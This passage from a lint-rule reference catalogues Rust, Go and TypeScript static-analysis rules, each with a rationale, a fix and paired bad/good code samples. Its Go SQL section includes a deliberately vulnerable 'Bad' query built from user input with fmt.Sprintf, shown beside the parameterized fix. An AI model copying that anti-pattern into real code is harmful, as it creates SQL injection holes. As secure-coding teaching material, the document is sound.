- **How to fix:** Use `std::mem::ManuallyDrop` with explicit lifetime guarantees or transfer ownership cleanly instead of `mem::forget`.

##### `RUST_STATIC_MUT`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Production code declares `static mut`, creating global unsynchronized mutable state.
- **Why it matters:** `static mut` invites data races and aliasing undefined behavior and is heavily restricted in Rust 2024.
- **How to fix:** Replace `static mut` with an immutable `static` holding an `Atomic*`, `OnceLock`/`LazyLock`, or `Mutex`/`RwLock`.

##### `RUST_UNSAFE_FN_NO_SAFETY_DOC`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public `unsafe fn` does not document caller preconditions in a `# Safety` rustdoc section.
- **Why it matters:** Callers cannot uphold safety invariants that are undocumented or hidden inside private `//` comments.
- **How to fix:** Add a `/// # Safety` rustdoc section listing every invariant callers must uphold before calling the function.

###### Examples (Unsafe & Soundness)

**`RUST_UNDOCUMENTED_UNSAFE` & `RUST_UNSAFE_FN_NO_SAFETY_DOC`** — Document caller preconditions in `/// # Safety` and local invariants in `// SAFETY:` (`>= 12` non-placeholder characters):

```rust
// Bad: neither rustdoc `# Safety` nor a concrete `// SAFETY:` invariant
pub unsafe fn read_byte(ptr: *const u8) -> u8 {
    unsafe { *ptr }
}

// Good: public preconditions in `# Safety` and concrete invariant at the `unsafe` block
/// Reads the single byte at `ptr`.
///
/// # Safety
/// `ptr` must be non-null, properly aligned, and point to an initialized `u8` for this call.
pub unsafe fn read_byte(ptr: *const u8) -> u8 {
    // SAFETY: Caller guarantees `ptr` is valid, aligned, and initialized per `# Safety`.
    unsafe { *ptr }
}
```

---

#### 2.2.5 BeautifulRust & Rust API Guidelines R1–R50 (14)

##### `RUST_RAW_BOOL_PARAM`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Function takes a raw `bool` parameter instead of a named two-variant enum.
- **Why it matters:** Boolean flags at call sites (`save(true)`) obscure intent and invite inverted-argument bugs.
- **How to fix:** Define a semantic enum (for example `enum SaveMode { DryRun, Apply }`) and accept that enum instead.

##### `RUST_BORROWED_OWNED_PARAM`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Function parameter accepts `&String`, `&Vec<T>`, or `&Box<T>` instead of a slice or borrow.
- **Why it matters:** Requiring a reference to an owned container prevents callers from passing string literals, slices, or stack arrays without extra allocations.
- **How to fix:** Change `&String` to `&str`, `&Vec<T>` to `&[T]`, and `&Box<T>` to `&T` so deref coercion accepts all callers.

##### `RUST_PUB_REF_OWNED_PARAM`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public library function accepts `&String`, `&Vec<T>`, `&PathBuf`, or `&Box<T>` instead of a borrowed slice/path.
- **Why it matters:** Requiring references to owned containers forces callers to allocate or double-indirection when `&str`, `&[T]`, `&Path`, or `&T` suffices (R6).
- **How to fix:** Accept `&str`, `&[T]`, `&Path` (or `impl AsRef<Path>`), or `&T` so deref coercion works for all callers.

##### `RUST_PUBLIC_GET_PREFIX`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public library getter method uses a Java/Python-style `get_` prefix (`pub fn get_<field>(&self)`).
- **Why it matters:** Rust API Guidelines (C-GETTER) name field accessors after the field (`name(&self)`) rather than `get_name(&self)`.
- **How to fix:** Drop the `get_` prefix (e.g. rename `get_timeout(&self)` to `timeout(&self)`) unless wrapping `get_ref`/`get_mut`.

##### `RUST_BUILDER_WITH_PREFIX`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public method on a `*Builder` type uses a `with_` prefix instead of field-named setters.
- **Why it matters:** Separate builder types follow Rust API Guidelines (R5) by naming setters directly after fields (`.timeout(d)` rather than `.with_timeout(d)`).
- **How to fix:** Drop the `with_` prefix on builder setters (reserve `with_*` for inherent constructors on the built type itself).

##### `RUST_PUBLIC_WEAK_ERROR`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public library API returns `anyhow::Result`, `Result<_, anyhow::Error>`, or `Result<_, ()>`.
- **Why it matters:** Library callers cannot match on opaque `anyhow::Error` or unit `()` errors to recover or surface diagnostics.
- **How to fix:** Return a concrete domain error enum implementing `Display` + `std::error::Error` (or `Option<T>` when failure has no details).

##### `RUST_BOX_DYN_ERROR_API`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public function returns type-erased `Box<dyn Error>` in its signature.
- **Why it matters:** Callers cannot reliably match error cases or handle failures cleanly without downcasting.
- **How to fix:** Return a concrete domain error enum or a self-explanatory error type (`Result<T, String>` / custom enum).

##### `RUST_PUBLIC_STRING_ERROR`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public library function returns `Result<_, String>` instead of a concrete typed error.
- **Why it matters:** String errors prevent callers from matching on failure kinds, lose `Error::source()` chains, and couple logic to prose wording (R14).
- **How to fix:** Return a domain error enum implementing `Display` + `std::error::Error` (e.g. via `thiserror`).

##### `RUST_RC_IN_PUBLIC_API`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public library function exposes `Rc<T>` or `RefCell<T>` in its signature.
- **Why it matters:** `Rc` and `RefCell` are `!Send` and `!Sync`, preventing callers from using your library across threads or async tasks.
- **How to fix:** Accept `&T`/`&mut T`/owned `T` or use thread-safe `Arc`/`Mutex` internally instead of leaking `Rc`/`RefCell` publicly.

##### `RUST_BOX_DYN_ANY`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public function signature exposes `dyn Any`, erasing static types across the API boundary.
- **Why it matters:** Passing `Box<dyn Any>` or `&dyn Any` replaces compile-time exhaustiveness with runtime downcast failures (common in dynamic-language ports).
- **How to fix:** Replace `dyn Any` with a typed `enum`, generic `<T: Trait>`, or domain-specific trait object.

##### `RUST_PROCESS_EXIT_IN_LIB`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Library crate calls `std::process::exit` / `process::exit` directly.
- **Why it matters:** Calling `process::exit` from library code skips all `Drop` destructors, flushes nothing, and prevents callers from handling errors.
- **How to fix:** Return a typed `Result::Err` to the binary entrypoint and exit only from `main`.

##### `RUST_CATCH_UNWIND_IN_LIB`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Production library code invokes `catch_unwind` for error handling or control flow.
- **Why it matters:** Panics signal bugs, not recoverable exceptions — `catch_unwind` is a no-op under `panic = "abort"` and can leave shared state inconsistent (R14).
- **How to fix:** Propagate recoverable failures via `Result` and reserve `catch_unwind` strictly for FFI boundaries.

##### `RUST_PUBLIC_RESULT_NO_ERRORS_DOC`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public library function returning `Result<...>` lacks a `# Errors` rustdoc section.
- **Why it matters:** Callers cannot reliably recover from failures unless the documentation states which conditions return `Err` (R19).
- **How to fix:** Add a `/// # Errors` section documenting the concrete error conditions.

##### `RUST_PRINTLN_IN_LIB`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Library crate calls `println!` or `eprintln!` directly inside library code.
- **Why it matters:** Library stdout/stderr writes corrupt structured terminal UIs, Model Context Protocol (MCP) standard-I/O streams, and caller logging.
- **How to fix:** Return structured data or errors, or emit logs through an injected callback/tracing facade.

###### Examples (BeautifulRust & API Guidelines)

**`RUST_RAW_BOOL_PARAM`** — Replace ambiguous boolean flags with a two-variant enum:

```rust
// Bad: call site `apply_patch(true)` gives no hint what `true` means
pub fn apply_patch(dry_run: bool) -> Result<(), PatchError> { /* ... */ Ok(()) }

// Good: self-documenting call site `apply_patch(ApplyMode::DryRun)`
pub enum ApplyMode { DryRun, Commit }
pub fn apply_patch(mode: ApplyMode) -> Result<(), PatchError> { /* ... */ Ok(()) }
```

**`RUST_PUBLIC_GET_PREFIX` & `RUST_PUB_REF_OWNED_PARAM`** — Idiomatic accessors and borrowed slice/path parameters:

```rust
// Bad: `get_` accessor prefix + `&PathBuf` forces callers to allocate a PathBuf
impl ServerConfig {
    pub fn get_port(&self) -> u16 { self.port }
}
pub fn load_manifest(path: &std::path::PathBuf) -> Result<Manifest, LoadError> { /* ... */ }

// Good: field-named accessor + `&Path` (or `impl AsRef<Path>`) + `# Errors` docs
impl ServerConfig {
    pub fn port(&self) -> u16 { self.port }
}
/// Loads a workspace manifest from `path`.
///
/// # Errors
/// Returns `LoadError::Io` if the file cannot be read, or `LoadError::Parse` on invalid TOML.
pub fn load_manifest(path: &std::path::Path) -> Result<Manifest, LoadError> { /* ... */ }
```

**`RUST_PUBLIC_STRING_ERROR`** — Return a structured `thiserror` error enum instead of `String`:

```rust
// Bad: callers cannot match variants and `Error::source()` is lost
pub fn parse_port(raw: &str) -> Result<u16, String> {
    raw.parse().map_err(|e| format!("bad port: {e}"))
}

// Good: typed, matchable error preserving the underlying cause
#[derive(Debug, thiserror::Error)]
pub enum PortError {
    #[error("invalid port '{input}': {source}")]
    Parse { input: String, #[source] source: std::num::ParseIntError },
}

/// Parses a TCP port number.
///
/// # Errors
/// Returns [`PortError::Parse`] when `raw` is not a valid `u16`.
pub fn parse_port(raw: &str) -> Result<u16, PortError> {
    raw.parse().map_err(|source| PortError::Parse { input: raw.to_string(), source })
}
```

---

#### 2.2.6 Error Handling & Lint Hygiene (9)

##### `RUST_SILENT_ERROR_DROP`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `let _ = ...` silently discards the result of a fallible I/O or channel operation.
- **Why it matters:** Dropping I/O, send, flush, or file errors hides partial writes, closed channels, and permission failures.
- **How to fix:** Propagate the error with `?`, match it explicitly, or handle the failure before continuing.

##### `RUST_SILENT_RESULT_OK`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Standalone statement calls `.ok();` and silently discards the resulting `Option` and error.
- **Why it matters:** Discarding `Result` via `.ok();` hides I/O, state, or cleanup failures without logging or documenting intent (R15).
- **How to fix:** Propagate with `?`, handle `Err(err)` explicitly, or log the failure instead of calling `.ok();`.

##### `RUST_CHECK_THEN_UNWRAP`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Checks `.is_some()` or `.is_ok()` in an `if` condition and then calls `.unwrap()`/`.expect()` on the same value.
- **Why it matters:** Check-then-unwrap duplicates the check, obscures ownership flow, and turns future edits into runtime panics.
- **How to fix:** Use pattern matching (`if let Some(v) = x { ... }` or `let Ok(v) = x else { ... };`) to extract the value safely.

##### `RUST_LOSSY_MAP_ERR`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Calls `.map_err(|_| ...)` and discards the underlying error value.
- **Why it matters:** Dropping the original error strips file paths, OS error codes, and root causes from diagnostics and error chains.
- **How to fix:** Capture the source error (`.map_err(|source| MyError::Io { path, source })`) or preserve it in your error variant.

##### `RUST_ALLOW_WITHOUT_REASON`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `#[allow(...)]` suppresses a compiler or Clippy lint without a `reason = "..."` attribute.
- **Why it matters:** Unexplained lint suppressions conceal bugs and remain long after the original workaround disappears.
- **How to fix:** Fix the underlying lint, or write `#[expect(lint, reason = "concrete invariant")]`.

##### `RUST_ALLOW_OVER_EXPECT`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Uses `#[allow(..., reason = "...")]` where `#[expect(..., reason = "...")]` should be used.
- **Why it matters:** `#[allow]` stays silent forever after the suppressed lint disappears, accumulating stale exemptions.
- **How to fix:** Replace `#[allow(lint, reason = "...")]` with `#[expect(lint, reason = "...")]` (supported since Rust 1.81).

##### `RUST_BROAD_ALLOW`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `#[allow(...)]` disables a broad lint group such as `warnings`, `unused`, or `clippy::all`.
- **Why it matters:** Group-level suppressions silence dozens of unrelated safety and correctness checks across an entire scope.
- **How to fix:** Target only the exact single lint needed with `#[expect(exact::lint, reason = "...")]`.

##### `RUST_TRIVIAL_LINT_REASON`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `#[allow]` or `#[expect]` uses a trivial `reason = "..."` placeholder.
- **Why it matters:** Placeholder lint reasons pass syntax checks without documenting why the suppression is safe.
- **How to fix:** Replace `reason = "..."` with a clear >= 12 char explanation of the invariant or constraint.

##### `RUST_DENY_WARNINGS_IN_SRC`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Source file sets crate-level `#![deny(warnings)]` or `#![forbid(warnings)]`.
- **Why it matters:** New Rust compiler and Clippy releases add new lints that abruptly break downstream builds when warnings are denied inside source.
- **How to fix:** Remove `#![deny(warnings)]` from source files and enforce `-D warnings` in CI or `deslop gate` instead.

###### Examples (Error Handling & Lint Hygiene)

**`RUST_LOSSY_MAP_ERR`** — Preserve the root cause rather than replacing it with `|_|`:

```rust
// Bad: OS permission/ENOENT reason is thrown away
fs::read_to_string(path).map_err(|_| ConfigError::ReadFailed(path.to_path_buf()))?;

// Good: preserve `source` so callers and logs show the exact failure cause
fs::read_to_string(path).map_err(|source| ConfigError::ReadFailed {
    path: path.to_path_buf(),
    source,
})?;
```

**`RUST_ALLOW_WITHOUT_REASON` / `RUST_ALLOW_OVER_EXPECT`** — Use `#[expect]` with a real reason (`>= 12` chars) so the compiler notifies you once the suppression is no longer needed:

```rust
// Bad: silent forever and explains nothing
#[allow(dead_code)]
fn win32_fallback() {}

// Good: self-expiring once used and explains why it exists
#[expect(dead_code, reason = "Invoked only under cfg(windows) backend builds")]
fn win32_fallback() {}
```

---

#### 2.2.7 Architecture, Cargo Manifests & Test Hygiene (10)

##### `RUST_WILDCARD_REEXPORT`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Public wildcard re-export (`pub use foo::*;`) blurs module boundaries.
- **Why it matters:** Wildcard re-exports hide symbol origins, leak internal items, and increase incremental rebuild blast radius.
- **How to fix:** Explicitly list the symbols you intend to export: `pub use foo::{TypeA, fn_b};`.

##### `RUST_GLOB_IMPORT`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Production code uses a wildcard import (`use module::*;`) outside a documented prelude.
- **Why it matters:** Glob imports obscure symbol origins and cause ambiguous name collisions when dependencies add new items.
- **How to fix:** Import the exact items used (`use module::{TypeA, fn_b};`) or restrict globs to `prelude::*` / `super::*` in tests.

##### `RUST_MISSING_MOD_FILE`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Out-of-line `mod <name>;` declaration does not match any `.rs` file on disk.
- **Why it matters:** Dangling `mod` declarations confuse `rustfmt` and fail compilation with opaque module lookup errors.
- **How to fix:** Create the missing `<name>.rs` or `<name>/mod.rs` file, or remove the unused `mod` declaration.

##### `RUST_CLONE_DENSITY`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Single production Rust file contains 8 or more `.clone()` calls.
- **Why it matters:** Heavy cloning often signals missing borrows (`&T`), missing `Arc<T>`, or tangled ownership.
- **How to fix:** Borrow slices/references (`&str`, `&[T]`) or pass `Arc` handles instead of cloning owned values repeatedly.

##### `RUST_UNJUSTIFIED_IGNORE_TEST`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Test uses `#[ignore]` without a substantive reason (`#[ignore = "..."]`).
- **Why it matters:** Unexplained `#[ignore]` attributes silently disable failing or obsolete tests while keeping `cargo test` green.
- **How to fix:** Fix and enable the test, or explain the external constraint in `#[ignore = "Requires live Postgres socket in CI"]` (>= 12 chars).

##### `RUST_UNPINNED_GIT_DEP`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `Cargo.toml` pulls a `git = "..."` dependency without pinning `rev = "..."` or `tag = "..."`.
- **Why it matters:** Floating git dependencies break reproducible builds whenever the upstream branch moves.
- **How to fix:** Pin the exact commit hash (`rev = "<sha>"`) or immutable release `tag` in `Cargo.toml`.

##### `RUST_WILDCARD_DEP_VERSION`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `Cargo.toml` specifies a wildcard `"*"` dependency version.
- **Why it matters:** Wildcard crate versions break crates.io publishing and accept arbitrary breaking major releases.
- **How to fix:** Specify an explicit Semantic Versioning (semver) requirement such as `"1.0"`.

##### `RUST_TOKIO_FULL_IN_LIB`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Library crate enables `tokio` with `features = ["full"]`.
- **Why it matters:** Pulling all Tokio features inside a library forces heavy timers, macros, and net stacks on every downstream binary.
- **How to fix:** List only the specific Tokio features the library actually uses (for example `features = ["sync"]`).

##### `RUST_OPENSSL_SYS_DEP`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `Cargo.toml` depends on `openssl` or `openssl-sys`.
- **Why it matters:** System OpenSSL bindings complicate cross-compilation across macOS, Linux headless hosts, and Windows.
- **How to fix:** Prefer pure-Rust TLS (`rustls`) or std-only tooling when no C OpenSSL binary interface (ABI) is required.

##### `RUST_OVERFLOW_CHECKS_DISABLED`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `[profile.*]` sets `overflow-checks = false`, disabling integer overflow protection.
- **Why it matters:** Silent integer wraparound turns arithmetic bounds mistakes into silent data corruption or security bugs.
- **How to fix:** Remove `overflow-checks = false` or use explicit `.wrapping_*`/`.saturating_*` arithmetic where wraparound is intended.

###### Example (Architecture & Manifest Hygiene)

**`RUST_TOKIO_FULL_IN_LIB` & `RUST_UNPINNED_GIT_DEP`**:

```toml
# Bad: Cargo.toml in a library crate
[dependencies]
tokio = { version = "1", features = ["full"] }
proto = { git = "https://example.com/proto.git" }

# Good: minimal feature slice + pinned immutable revision
[dependencies]
tokio = { version = "1", features = ["sync"] }
proto = { git = "https://example.com/proto.git", rev = "8a1c9f4d2e" }
```

---

### 2.3 `GO_*` — Go Safety, Concurrency, UI & Architecture Rules (18)

#### 2.3.1 Error & Panic Safety (5)

##### `GO_IGNORED_ERROR`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Production Go code explicitly discards an error or return value with `_ = ...`.
- **Why it matters:** Silently dropping Go errors masks disk-full writes, closed sockets, and failed validations until later corruption occurs.
- **How to fix:** Check the returned error with `if err != nil { return ... }` or handle cleanup failures explicitly.

##### `GO_PROD_PANIC`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Library package invokes `panic(...)` in production code instead of returning an error.
- **Why it matters:** Library panics crash the caller's entire Go process without allowing HTTP handlers or workers to return errors cleanly.
- **How to fix:** Return a descriptive `fmt.Errorf(...)` error so callers control retries and shutdown.

##### `GO_SILENT_RECOVER`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** `recover()` is called without checking or logging its recovered panic value.
- **Why it matters:** Bare `recover()` silently swallows serious runtime panics while leaving goroutines or partial state silently broken.
- **How to fix:** Capture `if r := recover(); r != nil { ... }` and log or convert the panic to an explicit error.

##### `GO_ERRORF_NO_WRAP`
- **Severity:** `warning` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Formats an error with `%v`/`%s` in `fmt.Errorf(...)` instead of `%w`.
- **Why it matters:** Formatting errors with `%v` or `err.Error()` severs the error chain so callers cannot match typed errors via `errors.Is` or `errors.As`.
- **How to fix:** Use `%w` with the error value (for example `fmt.Errorf("open config: %w", err)`).

##### `GO_OS_EXIT_IN_LIB`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Non-`main` package calls `os.Exit` or `log.Fatal*`, abruptly terminating the process.
- **Why it matters:** `os.Exit` and `log.Fatal*` skip all `defer` cleanups, break unit tests, and crash host apps instead of letting callers recover.
- **How to fix:** Return a descriptive error to the caller and reserve process exit strictly for `package main`.

###### Example (Go Error & Panic Safety)

```go
// Bad: severs error chain with %v and discards cleanup error
func LoadConfig(path string) error {
	f, err := os.Open(path)
	if err != nil {
		return fmt.Errorf("open config: %v", err)
	}
	_ = f.Close()
	return nil
}

// Good: preserves error chain with %w and handles close errors
func LoadConfig(path string) (err error) {
	f, err := os.Open(path)
	if err != nil {
		return fmt.Errorf("open config %s: %w", path, err)
	}
	defer func() {
		if cerr := f.Close(); cerr != nil && err == nil {
			err = fmt.Errorf("close config %s: %w", path, cerr)
		}
	}()
	return nil
}
```

---

#### 2.3.2 Concurrency, Timers & Reactive UI Thread Safety (6)

##### `GO_BG_CONTEXT_IN_HANDLER`
- **Severity:** `warning` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** HTTP handler uses `context.Background()` instead of propagating `r.Context()`.
- **Why it matters:** Detaching from the incoming request context leaks goroutines, database queries, and upstream requests after clients disconnect.
- **How to fix:** Derive timeouts from `r.Context()` (for example `ctx, cancel := context.WithTimeout(r.Context(), ...)`).

##### `GO_DEFER_IN_LOOP`
- **Severity:** `warning` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** `defer` statement runs inside a `for` loop body.
- **Why it matters:** Go runs deferred calls when the enclosing function returns, not at each loop iteration—leaking file descriptors and mutex locks until loop exit.
- **How to fix:** Extract the loop iteration body into a helper function or close/unlock explicitly at the end of each iteration.

##### `GO_TIME_AFTER_IN_LOOP`
- **Severity:** `warning` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Calls `time.After(...)` inside a `for` loop body.
- **Why it matters:** Each `time.After` allocates a timer that stays live until expiry; hot loops with `select` accumulate leaked timers.
- **How to fix:** Allocate one `time.NewTimer(d)` before the loop, `defer t.Stop()`, and reset it explicitly per iteration.

##### `GO_TICKER_NO_STOP`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Creates a local `time.NewTicker(...)` without calling `.Stop()` in the enclosing function.
- **Why it matters:** An unstopped `time.Ticker` retains its runtime timer and channel references until GC or goroutine exit, leaking memory and wakeups.
- **How to fix:** Add `defer ticker.Stop()` immediately after `time.NewTicker(...)` or store/return the ticker with explicit lifecycle ownership.

##### `GO_BG_UI_MUTATION`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Background goroutine mutates a reactive UI signal directly (`.Set(...)` / `.Update(...)`) outside `PostUI(...)`.
- **Why it matters:** Mutating UI signals from worker goroutines causes off-thread data races and torn widget redraws.
- **How to fix:** Marshal the state update onto the UI thread with `ui.PostUI(func() { signal.Set(value) })`.

##### `GO_VIEW_RENDER_SIGNAL_WRITE`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Synchronous `.Set(...)` or `.Update(...)` signal write inside a UI render function returning `ui.Node`.
- **Why it matters:** Mutating reactive signals during render creates feedback-loop redraws, torn frame state, and violates retained-view purity.
- **How to fix:** Compute derived display values via `ui.NewMemo` or `s.Dynamic` during render, and move signal writes into event handlers (`OnClick`) or `ui.Watch`.

###### Examples (Go Concurrency & Context Propagation)

**`GO_DEFER_IN_LOOP`**:

```go
// Bad: all opened files remain open until ProcessAll returns, exhausting FDs
func ProcessAll(paths []string) error {
	for _, p := range paths {
		f, err := os.Open(p)
		if err != nil {
			return err
		}
		defer f.Close()
		if err := handleFile(f); err != nil {
			return err
		}
	}
	return nil
}

// Good: extract per-iteration helper so `defer` runs at the end of every iteration
func ProcessAll(paths []string) error {
	for _, p := range paths {
		if err := processOne(p); err != nil {
			return err
		}
	}
	return nil
}

func processOne(p string) error {
	f, err := os.Open(p)
	if err != nil {
		return err
	}
	defer f.Close()
	return handleFile(f)
}
```

**`GO_BG_CONTEXT_IN_HANDLER`**:

```go
// Bad: ignores client disconnect and lets DB/RPC work run orphaned
func HandleOrder(w http.ResponseWriter, r *http.Request) {
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	_ = fetchOrder(ctx)
}

// Good: derive timeout from the incoming request context
func HandleOrder(w http.ResponseWriter, r *http.Request) {
	ctx, cancel := context.WithTimeout(r.Context(), 5*time.Second)
	defer cancel()
	_ = fetchOrder(ctx)
}
```

---

#### 2.3.3 HTTP, SQL & Subprocess Safety (6)

##### `GO_HTTP_DEFAULT_CLIENT`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Uses `http.Get`, `http.Post`, `http.Head`, or `http.DefaultClient` which have no request timeout.
- **Why it matters:** Go's default HTTP client uses a zero (infinite) timeout, allowing stalled upstream servers to hang worker goroutines forever.
- **How to fix:** Create a dedicated `&http.Client{Timeout: 10 * time.Second}` and issue requests via `http.NewRequestWithContext`.

##### `GO_HTTP_CLIENT_NO_TIMEOUT`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Constructs an `http.Client{...}` literal without setting `Timeout`.
- **Why it matters:** An `http.Client` with zero `Timeout` stalls forever on half-open TCP sockets just like `http.DefaultClient`.
- **How to fix:** Set an explicit `Timeout` (for example `&http.Client{Timeout: 10 * time.Second}`) or pass a bounded request context.

##### `GO_UNBOUNDED_HTTP_READ`
- **Severity:** `warning` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Reads an entire HTTP body with `io.ReadAll(*.Body)` without an `io.LimitReader` cap.
- **Why it matters:** An oversized or malicious HTTP response/request body can exhaust process memory when buffered unboundedly.
- **How to fix:** Wrap the body with `io.LimitReader(resp.Body, maxBytes)` before calling `io.ReadAll`.

##### `GO_SQL_STRING_CONCAT`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** SQL query string is dynamically assembled with `fmt.Sprintf` or `+` concatenation.
- **Why it matters:** Interpolating values into SQL strings opens SQL injection vulnerabilities and disables database prepared-plan caching.
- **How to fix:** Pass parameterized placeholders (`$1`, `?`) as arguments to `.QueryContext(ctx, query, args...)`.

##### `GO_UNREAD_CMD_PIPE`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Creates `StdoutPipe()` or `StderrPipe()` with `cmd.Start()` without reading the pipe or calling `Output()`.
- **Why it matters:** If the child process fills the ~64 KiB OS pipe buffer without a reader, the child blocks forever before `cmd.Wait()` can finish.
- **How to fix:** Read from the returned pipe before `cmd.Wait()`, or use `cmd.Output()` (stdout) or `cmd.CombinedOutput()`.

##### `GO_UNBOUNDED_EXEC_COMMAND`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Spawns an external subprocess with `exec.Command(...)` without a context deadline.
- **Why it matters:** Unbounded subprocesses (such as stalled `git`, `rg`, or helper binaries) can hang worker goroutines or UI actions indefinitely.
- **How to fix:** Derive a timeout context (`ctx, cancel := context.WithTimeout(...)`) and invoke `exec.CommandContext(ctx, ...)`.

###### Examples (Go HTTP & SQL Safety)

**`GO_SQL_STRING_CONCAT`**:

```go
// Bad: directly interpolates user input into SQL
func FindUser(ctx context.Context, db *sql.DB, id string) (*sql.Rows, error) {
	return db.QueryContext(ctx, fmt.Sprintf("SELECT id, email FROM users WHERE id = '%s'", id))
}

// Good: parameterized bind arguments prevent injection and enable plan caching
func FindUser(ctx context.Context, db *sql.DB, id string) (*sql.Rows, error) {
	return db.QueryContext(ctx, "SELECT id, email FROM users WHERE id = $1", id)
}
```

**`GO_HTTP_CLIENT_NO_TIMEOUT`**:

```go
// Bad: http.Client{} has Timeout == 0 (waits forever on stalled upstreams)
var client = &http.Client{}

// Good: explicit request timeout + bounded body read
var client = &http.Client{Timeout: 10 * time.Second}
```

---

#### 2.3.4 Package Architecture (1)

##### `GO_ARCH_BOUNDARY`
- **Severity:** `error` · **Language:** `go` · **Layer:** `D0-static`
- **Summary:** Go package import violates component dependency or third-party (`vendor`) allowlist rules in `.go-arch-lint.yml`.
- **Why it matters:** Unchecked cross-layer imports erode clean boundaries and create circular or infrastructure-leaking package graphs.
- **How to fix:** Move shared interfaces/models into an allowed component or declare the approved dependency explicitly in `.go-arch-lint.yml`.

###### Example (`.go-arch-lint.yml`)

```yaml
# .go-arch-lint.yml (v3)
version: 3
workdir: internal
components:
  domain:
    in: domain
  infra:
    in: infra
deps:
  domain:
    mayDependOn: []
  infra:
    mayDependOn:
      - domain
```

```go
// Bad: internal/domain/service.go imports internal/infra (violates mayDependOn: [])
import "example.com/app/internal/infra"

// Good: define interface in internal/domain and inject implementation from internal/infra
```

---

### 2.4 `TS_*` — TypeScript Safety, Async & Architecture Rules (11)

#### 2.4.1 Type Safety, Suppressions & Secrets (4)

##### `TS_EXPLICIT_ANY`
- **Severity:** `error` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** Production TypeScript code uses `any` (`: any`, `as any`, or `<any>`), disabling static type checking.
- **Why it matters:** Every `any` acts as an infectious hole in the type system that silently passes runtime shape mismatches downstream.
- **How to fix:** Use `unknown` with runtime narrowing, a specific interface, or generics instead of `any`.

##### `TS_TYPE_LAUNDERING`
- **Severity:** `error` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** Uses double-cast type laundering (`as unknown as T` or `as any as T`) without a `// SAFETY:` justification.
- **Why it matters:** Double-casting coerces incompatible types cleanly past TypeScript while crashing at runtime on missing fields.
- **How to fix:** Validate with a type guard or schema decoder instead of casting, or add `// SAFETY: <reason >= 12 chars>` proving the invariant.

##### `TS_SUPPRESSION_NO_REASON`
- **Severity:** `error` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** `@ts-ignore`, `@ts-nocheck`, `@ts-expect-error`, or `eslint-disable` has no concrete explanation.
- **Why it matters:** Unexplained suppressions let real compiler and linter failures rot unnoticed across refactors.
